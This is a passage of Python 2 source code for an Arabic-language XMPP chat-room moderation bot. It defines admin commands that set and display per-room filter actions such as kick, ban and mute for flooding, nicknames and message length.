        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_FCON8[s[1]]["len"]=p
                write_file(MUC_FCONX8_FILE, str(MUC_FCON8))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')] and "len" not in ''.join(MUC_FCON8[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(FILTER_FLOOD))	
                else:
                        f = ''.join(MUC_FCON8[s[1]]["len"])		
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(f if not f.isspace() else '..؟'))	
                        
def add_nickzz(t, s, p):
 if "off" in FILTER_Nick_AbD: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_nickzz:
                MUC_nickzz[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_nickzz[s[1]]["nickzz"]=p
                write_file(MUC_nickzz_FILE, str(MUC_nickzz))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')] and "nickzz" not in ''.join(MUC_nickzz[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(FILTER_Nick_AbD))	
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')]:
                        f = ''.join(MUC_nickzz[s[1]]["nickzz"])		
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(f if not f.isspace() else '..؟'))						


def add_nickss(t, s, p):
 if "off" in FILTER_Nick_Rep: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_nickss:
                MUC_nickss[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_nickss[s[1]]["nickss"]=p
                write_file(MUC_nickss_FILE, str(MUC_nickss))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:   
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')] and "nickss" not in ''.join(MUC_nickss[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(FILTER_Nick_Rep))		
                else:
                        f = ''.join(MUC_nickss[s[1]]["nickss"])		
                        reply(t, s, s[2]+' : '+XFilterRE[6]%(f if not f.isspace() else '..؟'))		


def add_cens9(t, s, p):
 if "off" in NEWMSG_REP: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
        if not s[1] in GROUPCHATS:
                return
        if not s[1] in MUC_MSG9:
                MUC_MSG9[s[1]]={}
        if p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')]:
                MUC_MSG9[s[1]]["cans"]=p
                write_file(MUC_MSG9_FILE, str(MUC_MSG9))
                reply(t, s, s[2]+' : '+XFilterRE[8])
                load_banos444()
        else:
                if not p in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')] and "cans" not in ''.join(MUC_MSG9[s[1]].keys()):	
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(NEWMSG_REP))	
                else:
                        f = ''.join(MUC_MSG9[s[1]]["cans"])		
                        reply(t, s, s[2]+' : '+XFilterRE[4]%(f if not f.isspace() else '..؟'))
			
def load_banos444():
        try:
                fp1 = file("plugins/BAN.py")
                exec fp1 in globals()
                fp1.close()
        except:
                raise
				
def MUC_NICK_NEW1(t, s, p):
 f=''
 if not s[1] in GROUPCHATS: return
 if not s[1] in MUC_NICK_NEW: MUC_NICK_NEW[s[1]]={} 
 if not p:
   if "تفعيل".decode('utf8') in (MUC_NICK_NEW[s[1]].keys()): 
    f=X_Filter_Change_Nick[1]
    reply(t, s, s[2]+' : '+f) 	
   else: 
    f = X_Filter_Change_Nick[2] 	
    reply(t, s, s[2]+' : '+f) 
 else: 
  if p in ['تفعيل'.decode('utf8')]:
   if 'تفعيل'.decode('utf8') not in MUC_NICK_NEW[s[1]].keys():
    MUC_NICK_NEW[s[1]]["تفعيل".decode('utf8')]={}
    write_file(MUC_NICK_NEW_FILE, str(MUC_NICK_NEW))
    reply(t, s, s[2]+' : '+X_Filter_Change_Nick[3])
   else: reply(t,s,X_Filter_Change_Nick[6])
  elif p in ['تعطيل'.decode('utf8')]:
   if 'تفعيل'.decode('utf8') in MUC_NICK_NEW[s[1]].keys(): 
    del MUC_NICK_NEW[s[1]]
    write_file(MUC_NICK_NEW_FILE, str(MUC_NICK_NEW))
    reply(t, s, s[2]+' : '+X_Filter_Change_Nick[4])
   else: reply(t,s,X_Filter_Change_Nick[7])
  else:     
   reply(t, s,X_Filter_Change_Nick[5])
   
register(MUC_NICK_NEW1, X_Filter_Change_Nick[0], 30)  


def add_AR_EN(t, s, p):
 if "no" in FILTER_GOOD_LANG: reply(t, s, s[2]+' : '+"يرجى التحدث مع مصمم البوت حول هذا الامر")
 else:
  f=''
  if not s[1] in GROUPCHATS: return
  if not p:
   try:f = ''.join(MUC_AR_EN[s[1]])	
   except: f = 'تعطيل'.decode('utf8')  
   reply(t, s, s[2]+' : '+X_Filter_Ar_En[1]%(f)) 
  else: 
   if p in ['تفعيل'.decode('utf8')]:
    if not s[1] in MUC_AR_EN:
     MUC_AR_EN[s[1]]={} 
    MUC_AR_EN[s[1]]=["تفعيل".decode('utf8')]
    write_file(MUC_AR_EN_FILE, str(MUC_AR_EN))
    reply(t, s, s[2]+' : '+X_Filter_Ar_En[2])
   elif p in ['تعطيل'.decode('utf8')]:
    if not s[1] in MUC_AR_EN:
     MUC_AR_EN[s[1]]={} 
    MUC_AR_EN[s[1]]=["تعطيل".decode('utf8')]
    write_file(MUC_AR_EN_FILE, str(MUC_AR_EN))
    reply(t, s, s[2]+' : '+X_Filter_Ar_En[3])
   else:
    try:f = ''.join(MUC_AR_EN[s[1]])	
    except: f = ' '     
    reply(t, s, s[2]+' : '+X_Filter_Ar_En[1]%(f))


NEW_REPXE=X_Order[1]
NEW_REPXE1 = X_Order[2]
NEW_REPXE3=X_Order[3]
   
def HND_LEN(t, s, p):
 f=''
 if not s[1] in GROUPCHATS: return
 if not p:
  reply(t, s, s[2]+' : '+NEW_REPXE3)  
 else: 
  sp=p.split()  
  if sp[0] ==XFilter[12]: #muc_filter_large
   if not "MaxMsg" in MUC_LIN_FILTER:
    MUC_LIN_FILTER["MaxMsg"]={}   
   if not s[1] in MUC_LIN_FILTER["MaxMsg"]: 
    MUC_LIN_FILTER["MaxMsg"][s[1]]={} 
   try:   	
      MUC_LIN_FILTER["MaxMsg"][s[1]]=int(sp[1])
      write_file(MUC_LIN_FILTER_FILE, str(MUC_LIN_FILTER))
      reply(t, s, s[2]+' : '+NEW_REPXE)
   except:   
    try: reply(t, s, s[2]+' : '+X_Order[4]%int("".join(str(MUC_LIN_FILTER["MaxMsg"][s[1]]))))	 
    except: reply(t, s, s[2]+' : '+X_Order[4]%str(MaXMsg)) 

  elif sp[0] ==XFilter[15]: #muc_filter_msg_space   
   if not "MaxSpace" in MUC_LIN_FILTER:
    MUC_LIN_FILTER["MaxSpace"]={}   
   if not s[1] in MUC_LIN_FILTER["MaxSpace"]:
    MUC_LIN_FILTER["MaxSpace"][s[1]]={}  	
   try:   	
      MUC_LIN_FILTER["MaxSpace"][s[1]]=int(sp[1])
      write_file(MUC_LIN_FILTER_FILE, str(MUC_LIN_FILTER))
      reply(t, s, s[2]+' : '+NEW_REPXE)
   except: 
    try: reply(t, s, s[2]+' : '+X_Order[4]%int("".join(str(MUC_LIN_FILTER["MaxSpace"][s[1]]))))	 
    except: reply(t, s, s[2]+' : '+X_Order[4]%str(SPACE))

   
  elif sp[0] ==XFilter[17]: #muc_filter_msg_flood  
   if not "MaxFlood" in MUC_LIN_FILTER:
    MUC_LIN_FILTER["MaxFlood"]={}   
   if not s[1] in MUC_LIN_FILTER["MaxFlood"]:
    MUC_LIN_FILTER["MaxFlood"][s[1]]={}  	
   try:   		
      MUC_LIN_FILTER["MaxFlood"][s[1]]=int(sp[1])
      write_file(MUC_LIN_FILTER_FILE, str(MUC_LIN_FILTER))
      reply(t, s, s[2]+' : '+NEW_REPXE)	  
   except: 
    try: reply(t, s, s[2]+' : '+X_Order[4]%int("".join(str(MUC_LIN_FILTER["MaxFlood"][s[1]]))))	 
    except: reply(t, s, s[2]+' : '+X_Order[4]%str(Flood)) 	   	 
	
  elif sp[0] ==XFilter[2]: #muc_filter_large_res 
   if not "MaxRes" in MUC_LIN_FILTER:
    MUC_LIN_FILTER["MaxRes"]={}   
   if not s[1] in MUC_LIN_FILTER["MaxRes"]:
    MUC_LIN_FILTER["MaxRes"][s[1]]={}  	
   try:   	
      MUC_LIN_FILTER["MaxRes"][s[1]]=int(sp[1])
      write_file(MUC_LIN_FILTER_FILE, str(MUC_LIN_FILTER))
      reply(t, s, s[2]+' : '+NEW_REPXE)	  
   except: 
    try: reply(t, s, s[2]+' : '+X_Order[4]%int("".join(str(MUC_LIN_FILTER["MaxRes"][s[1]]))))	 
    except: reply(t, s, s[2]+' : '+X_Order[4]%str(MAX_RES))  		
	
  elif sp[0] ==XFilter[6]: #muc_filter_large_nick
   if not "MaxNick" in MUC_LIN_FILTER:
    MUC_LIN_FILTER["MaxNick"]={}   
   if not s[1] in MUC_LIN_FILTER["MaxNick"]:
    MUC_LIN_FILTER["MaxNick"][s[1]]={}  	
   try:   	
      MUC_LIN_FILTER["MaxNick"][s[1]]=int(sp[1])
      write_file(MUC_LIN_FILTER_FILE, str(MUC_LIN_FILTER))
      reply(t, s, s[2]+' : '+NEW_REPXE)	  
   except: 
    try: reply(t, s, s[2]+' : '+X_Order[4]%int("".join(str(MUC_LIN_FILTER["MaxNick"][s[1]]))))	 
    except: reply(t, s, s[2]+' : '+X_Order[4]%str(MAXNICK)) 	

  elif sp[0] ==XFilter[3]: #muc_filter_large_status
   if not "MaxStatus" in MUC_LIN_FILTER:
    MUC_LIN_FILTER["MaxStatus"]={}   
   if not s[1] in MUC_LIN_FILTER["MaxStatus"]:
    MUC_LIN_FILTER["MaxStatus"][s[1]]={}  	
   try:   	
      MUC_LIN_FILTER["MaxStatus"][s[1]]=int(sp[1])
      write_file(MUC_LIN_FILTER_FILE, str(MUC_LIN_FILTER))
      reply(t, s, s[2]+' : '+NEW_REPXE)	  
   except: 
    try: reply(t, s, s[2]+' : '+X_Order[4]%int("".join(str(MUC_LIN_FILTER["MaxStatus"][s[1]]))))	 
    except: reply(t, s, s[2]+' : '+X_Order[4]%str(MAXSTATUS))    

  elif sp[0] =="flood_status": #muc_filter_flood_status
   if not "FloodStatus" in MUC_LIN_FILTER:
    MUC_LIN_FILTER["FloodStatus"]={}   
   if not s[1] in MUC_LIN_FILTER["FloodStatus"]:
    MUC_LIN_FILTER["FloodStatus"][s[1]]={}  	
   try:   	
      MUC_LIN_FILTER["FloodStatus"][s[1]]=int(sp[1])
      write_file(MUC_LIN_FILTER_FILE, str(MUC_LIN_FILTER))
      reply(t, s, s[2]+' : '+NEW_REPXE)	  
   except: 
    try: reply(t, s, s[2]+' : '+X_Order[4]%int("".join(str(MUC_LIN_FILTER["FloodStatus"][s[1]]))))	 
    except: reply(t, s, s[2]+' : '+X_Order[4]%str(MAXSTATUS_Flood))	
	

  elif sp[0] =="flood_nick": #muc_filter_flood_nicks
   if not "FloodNick" in MUC_LIN_FILTER:
    MUC_LIN_FILTER["FloodNick"]={}   
   if not s[1] in MUC_LIN_FILTER["FloodNick"]:
    MUC_LIN_FILTER["FloodNick"][s[1]]={}  	
   try:   		
      MUC_LIN_FILTER["FloodNick"][s[1]]=int(sp[1])
      write_file(MUC_LIN_FILTER_FILE, str(MUC_LIN_FILTER))
      reply(t, s, s[2]+' : '+NEW_REPXE)	  
   except: 
    try: reply(t, s, s[2]+' : '+X_Order[4]%int("".join(str(MUC_LIN_FILTER["FloodNick"][s[1]]))))	 
    except: reply(t, s, s[2]+' : '+X_Order[4]%str(MAXNICK_Flood))	
   
  else:   reply(t, s, s[2]+' : '+NEW_REPXE3)
   
register(HND_LEN, X_Order[0], 30)  
   
register(add_AR_EN, X_Filter_Ar_En[0], 30)    
register(add_cens9, XFilter[20], 30) 			 
register(add_nickss, XFilter[19], 30)          		
register(add_nickzz, XFilter[18], 30)            
register(MSG_NONE4, XFilter[14], 30)	
register(MSG_SPACE4, XFilter[15], 30)  
register(MUC_SPAM2e, XFilter[16], 30)   
register(add_flood, XFilter[17], 30)          			
register(FAST_JOIN, XFilter[13], 30)		
register(add_nickz, XFilter[0], 30)			
register(add_nickr, XFilter[1], 30)			
register(add_resx, XFilter[2], 30)		
register(add_statusx, XFilter[3], 30)	
register(add_statusr, XFilter[4], 30)	
register(add_statusz, XFilter[5], 30)			
register(add_nickx, XFilter[6], 30)				
register(add_speed, XFilter[7], 30)		
register(add_rep, XFilter[8], 30) 			
register(add_answer, XFilter[9], 30) 		
register(add_adb, XFilter[10], 30) 		
register(add_cens, XFilter[11], 30)  		
register(add_len, XFilter[12], 30)		

######################################################
######################################################

filter_show=GLobal_Filter[1]
oktap=GLobal_Filter[2]
tolsx1=GLobal_Filter[3]
tolsx2=GLobal_Filter[4]
tolsx3=GLobal_Filter[5]
tolsx4=GLobal_Filter[6]
ar_en_muc= GLobal_Filter[7]
global_filter_vew = GLobal_Filter[8]


def add_banosa1x4(t, s, p):
 f = ''
 if not s[1] in GROUPCHATS: return
 if s[1] not in smart:
  smart[s[1]]={} 
 if not p: 
  f="\n"+'\n'.join(smart[s[1]]) 
  if t in ['groupchat']: reply(t,s,s[2]+' : '+"تم ارسال البيانات اليك في الخاص") 
  reply('chat',s,f) 
 else:
  sp=p.split() 
  try:
    msgs=sp[1]
  except: msgs = s[2] 

  if not sp[0] in smart[s[1]].keys(): 
   smart[s[1]][sp[0]]={} 
   smart[s[1]][sp[0]]["حجب".decode('utf8')]={} 	 
   smart[s[1]][sp[0]]["حجب".decode('utf8')][msgs]={} 	
   write_file(smart_FILE, str(smart))     
   reply(t,s,s[2]+' : '+"تم")				
  else: 
   del smart[s[1]][sp[0]]	
   smart[s[1]][sp[0]]={}   
   smart[s[1]][sp[0]]["حجب".decode('utf8')]={} 	
   smart[s[1]][sp[0]]["حجب".decode('utf8')][msgs]={} 	
   write_file(smart_FILE, str(smart))     
   reply(t,s,s[2]+' : '+"تم تحديث الامر")	  
register(add_banosa1x4, XFilter[21], 30)
def add_banosa2x2(t, s, p):
 f = ''
 if not s[1] in GROUPCHATS: return
 if s[1] not in smart:
  smart[s[1]]={} 
 if not p: 
  f="\n"+'\n'.join(smart[s[1]]) 
  if t in ['groupchat']: reply(t,s,s[2]+' : '+"تم ارسال البيانات اليك في الخاص") 
  reply('chat',s,f) 
 else:
  sp=p.split() 
  if sp[0] in smart[s[1]].keys(): 
   del smart[s[1]][sp[0]]		
   write_file(smart_FILE, str(smart))     
   reply(t,s,s[2]+' : '+"تم حذف الامر")				
  else:   
   reply(t,s,s[2]+' : '+"غير موجود")	  
register(add_banosa2x2, XFilter[22], 30)
##all add

def add_banosa1x41(t, s, p):
 f = ''
 if not s[1] in GROUPCHATS: return
 if s[1] not in BADall:
  BADall[s[1]]={} 
 if not p: 
  f="\n"+'\n'.join(BADall[s[1]]) 
  if t in ['groupchat']: reply(t,s,s[2]+' : '+"تم ارسال البيانات اليك في الخاص") 
  reply('chat',s,f) 
 else:
  sp=p.split() 
  try:
    msgs=sp[1]
  except: msgs = s[2] 
 
  if not sp[0] in BADall[s[1]].keys(): 
   BADall[s[1]][sp[0]]={} 
   BADall[s[1]][sp[0]]["حجب".decode('utf8')]={} 	 
   BADall[s[1]][sp[0]]["حجب".decode('utf8')][msgs]={} 	
   write_file(BADall_FILE, str(BADall))    
   reply(t,s,s[2]+' : '+"ok")				
  else: 
   del BADall[s[1]][sp[0]]	
   BADall[s[1]][sp[0]]={}   
   BADall[s[1]][sp[0]]["حجب".decode('utf8')]={} 	
   BADall[s[1]][sp[0]]["حجب".decode('utf8')][msgs]={} 	
   write_file(BADall_FILE, str(BADall))     
   reply(t,s,s[2]+' : '+"ok1111")	  
register(add_banosa1x41, XFilter[23], 30)
def add_banosa2x21(t, s, p):
 f = ''
 if not s[1] in GROUPCHATS: return
 if s[1] not in BADall:
  BADall[s[1]]={} 
 if not p: 
  f="\n"+'\n'.join(BADall[s[1]]) 
  if t in ['groupchat']: reply(t,s,s[2]+' : '+"تم ارسال البيانات اليك في الخاص") 
  reply('chat',s,f) 
 else:
  sp=p.split() 
  if sp[0] in BADall[s[1]].keys(): 
   del BADall[s[1]][sp[0]]		
   write_file(BADall_FILE, str(BADall))     
   reply(t,s,s[2]+' : '+"تم الحذف")				
  else:   
   reply(t,s,s[2]+' : '+"غير موجود")	  
register(add_banosa2x21, XFilter[24], 30)

def melocy_filter_g(t, s, p):
 for x in GROUPCHATS:
  room=x  
 if not p: reply(t, s, s[2]+' : '+global_filter_vew)
 else: 
   sp=p.split() 
   order1=['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8'),'تغيير'.decode('utf8')]
   order2=['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'تغيير'.decode('utf8')]   
   if sp[0] == XFilter[20]: 
    if " " in p:   
     if sp[1] in order1 :     
      new3(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx1) 	
    else: reply(t, s, s[2]+' : '+tolsx1) 	 
   elif sp[0] == XFilter[19]:
    if " " in p:   
     if sp[1] in order2 :     
      new4(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx2) 	
    else: reply(t, s, s[2]+' : '+tolsx2) 
   elif sp[0] == X_Filter_Ar_En[0]:###
    if " " in p:   
     if sp[1] in ['تفعيل'.decode('utf8'),'تعطيل'.decode('utf8')] :     
      new50(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+ar_en_muc) 	
    else: reply(t, s, s[2]+' : '+ar_en_muc) 	##
   elif sp[0] == XFilter[18]:
    if " " in p:   
     if sp[1] in order2 :     
      new5(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx2) 	
    else: reply(t, s, s[2]+' : '+tolsx2) 	
   elif sp[0] == XFilter[14]:
    if " " in p:   
     if sp[1] in order1 :     
      new6(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx1) 	
    else: reply(t, s, s[2]+' : '+tolsx1) 	
   elif sp[0] == XFilter[15]:
    if " " in p:   
     if sp[1] in order1 :     
      new7(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx1) 	
    else: reply(t, s, s[2]+' : '+tolsx1) 	
   elif sp[0] == XFilter[16]:
    if " " in p:   
     if sp[1] in order1 :     
      new8(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx1) 	
    else: reply(t, s, s[2]+' : '+tolsx1) 	
   elif sp[0] == XFilter[17]:
    if " " in p:   
     if sp[1] in order1 :     
      new9(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx1) 	
    else: reply(t, s, s[2]+' : '+tolsx1) 	
   elif sp[0] == XFilter[13]:
    if " " in p:   
     if sp[1] in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8')] :     
      new10(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx3) 	
    else: reply(t, s, s[2]+' : '+tolsx3) 	
   elif sp[0] == XFilter[0]:
    if " " in p:   
     if sp[1] in order2 :     
      new11(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx2) 	
    else: reply(t, s, s[2]+' : '+tolsx2) 	
   elif sp[0] == XFilter[1]:
    if " " in p:   
     if sp[1] in order2 :     
      new12(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx2) 	
    else: reply(t, s, s[2]+' : '+tolsx2) 	
   elif sp[0] == XFilter[2]:
    if " " in p:   
     if sp[1] in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8')] :     
      new13(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx3) 	
    else: reply(t, s, s[2]+' : '+tolsx3) 	
   elif sp[0] == XFilter[6]:
    if " " in p:   
     if sp[1] in order2 :     
      new14(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx2) 	
    else: reply(t, s, s[2]+' : '+tolsx2) 	
   elif sp[0] == XFilter[3]:
    if " " in p:   
     if sp[1] in order2 :     
      new15(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx2) 	
    else: reply(t, s, s[2]+' : '+tolsx2) 	
   elif sp[0] ==XFilter[4]:
    if " " in p:   
     if sp[1] in order2 :     
      new16(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx2) 	
    else: reply(t, s, s[2]+' : '+tolsx2) 	
   elif sp[0] == XFilter[5]:
    if " " in p:   
     if sp[1] in order2 :     
      new17(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx2) 	
    else: reply(t, s, s[2]+' : '+tolsx2) 	
   elif sp[0] ==XFilter[7]:
    if " " in p:   
     if sp[1] in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8')] :     
      new18(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx4) 	
    else: reply(t, s, s[2]+' : '+tolsx4) 	
   elif sp[0] == XFilter[8]:
    if " " in p:   
     if sp[1] in ['تعطيل'.decode('utf8'),'فصل'.decode('utf8'),'حجب'.decode('utf8'),'طرد'.decode('utf8'),'صامت'.decode('utf8')] :     
      new19(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx4) 	
    else: reply(t, s, s[2]+' : '+tolsx4) 	
   elif sp[0] == XFilter[9]: 
    if " " in p:   
     if sp[1] in order1 :     
      new20(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx1) 	
    else: reply(t, s, s[2]+' : '+tolsx1) 	
   elif sp[0] == XFilter[10]: 
    if " " in p:   
     if sp[1] in order1 :     
      new21(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx1) 	
    else: reply(t, s, s[2]+' : '+tolsx1) 	
   elif sp[0] == XFilter[11]: 
    if " " in p:   
     if sp[1] in order1 :     
      new22(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx1) 	
    else: reply(t, s, s[2]+' : '+tolsx1) 
   elif sp[0] == XFilter[12]: 
    if " " in p:   
     if sp[1] in order1 :     
      new23(sp[1])	   	
      reply(t, s, s[2]+' : '+oktap) 
     else: reply(t, s, s[2]+' : '+tolsx1) 	
    else: reply(t, s, s[2]+' : '+tolsx1)	
	
   elif sp[0] == filter_show and sp[1]==XFilter[12]: 
     rep=''
     for x in MUC_FCON:
      rep+=x+": "        
      rep+=MUC_FCON[x]['len']+"\n"  
     reply(t, s, s[2]+' : '+"\n"+rep)	
	 
   elif sp[0] == filter_show and sp[1]==XFilter[11]: 
     rep=''
     for x in MUC_MSG:
      rep+=x+": "        
      rep+=MUC_MSG[x]['cans']+"\n" 
     reply(t, s, s[2]+' : '+"\n"+rep)	
	 
   elif sp[0] == filter_show and sp[1]==XFilter[10]: 
     rep=''
     for x in MUC_adb:
      rep+=x+": "        
      rep+=MUC_adb[x]['adblock']+"\n"
  
     reply(t, s, s[2]+' : '+"\n"+rep)	

   elif sp[0] == filter_show and sp[1]==XFilter[9]: 
     rep=''
     for x in MUC_answer:
      rep+=x+": "        
      rep+=MUC_answer[x]['answer']+"\n"
  
     reply(t, s, s[2]+' : '+"\n"+rep)	 
	 
   elif sp[0] == filter_show and sp[1]==XFilter[8]: 
     rep=''
     for x in MUC_rep:
      rep+=x+": "        
      rep+=MUC_rep[x]['rep']+"\n"

     reply(t, s, s[2]+' : '+"\n"+rep)	 
	 
   elif sp[0] == filter_show and sp[1]==XFilter[7]: 
     rep=''
     for x in MUC_speed:
      rep+=x+": "        
      rep+=MUC_speed[x]['speed']+"\n"
  
     reply(t, s, s[2]+' : '+"\n"+rep)		

   elif sp[0] == filter_show and sp[1]==XFilter[5]: 
     rep=''
     for x in MUC_statusz:
      rep+=x+": "        
      rep+=MUC_statusz[x]['statusz']+"\n"
  
     reply(t, s, s[2]+' : '+"\n"+rep)	

   elif sp[0] == filter_show and sp[1]==XFilter[4]: 
     rep=''
     for x in MUC_statusr:
      rep+=x+": "        
      rep+=MUC_statusr[x]['statusr']+"\n" 
     reply(t, s, s[2]+' : '+"\n"+rep)	

   elif sp[0] == filter_show and sp[1]==XFilter[3]: 
     rep=''
     for x in MUC_status:
      rep+=x+": "        
      rep+=MUC_status[x]['status']+"\n"
 
     reply(t, s, s[2]+' : '+"\n"+rep)	
	 
   elif sp[0] == filter_show and sp[1]==XFilter[6]: 
     rep=''
     for x in MUC_nick:
      rep+=x+": "        
      rep+=MUC_nick[x]['nick']+"\n"  
     reply(t, s, s[2]+' : '+"\n"+rep)		
	 
   elif sp[0] == filter_show and sp[1]==XFilter[2]: 
     rep=''
     for x in MUC_res:
      rep+=x+": "        
      rep+=MUC_res[x]['res']+"\n"
 
     reply(t, s, s[2]+' : '+"\n"+rep)		
	 
   elif sp[0] == filter_show and sp[1]==XFilter[1]: 
     rep=''
     for x in MUC_nickr:
      rep+=x+": "        
      rep+=MUC_nickr[x]['nickr']+"\n"
  
     reply(t, s, s[2]+' : '+"\n"+rep)	
	 
   elif sp[0] == filter_show and sp[1]==XFilter[0]: 
     rep=''
     for x in MUC_nickz:
      rep+=x+": "        
      rep+=MUC_nickz[x]['nickz']+"\n"  
     reply(t, s, s[2]+' : '+"\n"+rep)		

   elif sp[0] == filter_show and sp[1]==XFilter[13]: 
     rep=''
     for x in FAST_JOIN:
      rep+=x+": "        
      rep+=FAST_JOIN[x]['JOIN']+"\n"
  
     reply(t, s, s[2]+' : '+"\n"+rep)

   elif sp[0] == filter_show and sp[1]==XFilter[17]: 
     rep=''
     for x in MUC_FCON8:
      rep+=x+": "        
      rep+=MUC_FCON8[x]['len']+"\n"
  
     reply(t, s, s[2]+' : '+"\n"+rep)	
	 
   elif sp[0] == filter_show and sp[1]==XFilter[16]: 
     rep=''
     for x in MUC_SPAM2:
      rep+=x+": "        
      rep+=MUC_SPAM2[x]['spam2']+"\n"
	  
     reply(t, s, s[2]+' : '+"\n"+rep)	
	 
   elif sp[0] == filter_show and sp[1]==XFilter[15]: 
     rep=''
     for x in SPACE_MSGX:
      rep+=x+": "        
      rep+=SPACE_MSGX[x]['space']+"\n"

     reply(t, s, s[2]+' : '+"\n"+rep)	 
	 
   elif sp[0] == filter_show and sp[1]==XFilter[14]: 
     rep=''
     for x in NONE_MSGXX:
      rep+=x+": "        
      rep+=NONE_MSGXX[x]['none']+"\n"
  
     reply(t, s, s[2]+' : '+"\n"+rep)	 
	 
   elif sp[0] == filter_show and sp[1]==XFilter[18]: 
     rep=''
     for x in MUC_nickzz:
      rep+=x+": "        
      rep+=MUC_nickzz[x]['nickzz']+"\n"  
     reply(t, s, s[2]+' : '+"\n"+rep)		
 
   elif sp[0] == filter_show and sp[1]==XFilter[20]: 
     rep=''
     for x in MUC_MSG9:
      rep+=x+": "        
      rep+=MUC_MSG9[x]['cans']+"\n"

     reply(t, s, s[2]+' : '+"\n"+rep)		

   elif sp[0] == filter_show and sp[1]==XFilter[19]: 
     rep=''
     for x in MUC_nickss:
      rep+=x+": "        
      rep+=MUC_nickss[x]['nickss']+"\n"
 
     reply(t, s, s[2]+' : '+"\n"+rep)	 
 	
   
   elif sp[0] == filter_show and sp[1]==X_Filter_Ar_En[0]: 
     rep=''
     for x in MUC_AR_EN:
      rep+=x+": "          
      rep+=str(MUC_AR_EN[x])+"\n"
     reply(t, s, s[2]+' : '+"\n"+rep)	 
   else: reply(t, s, s[2]+' : '+"\n"+global_filter_vew)   
register(melocy_filter_g, GLobal_Filter[0], 100)

def new50(p):
 for x in GROUPCHATS:
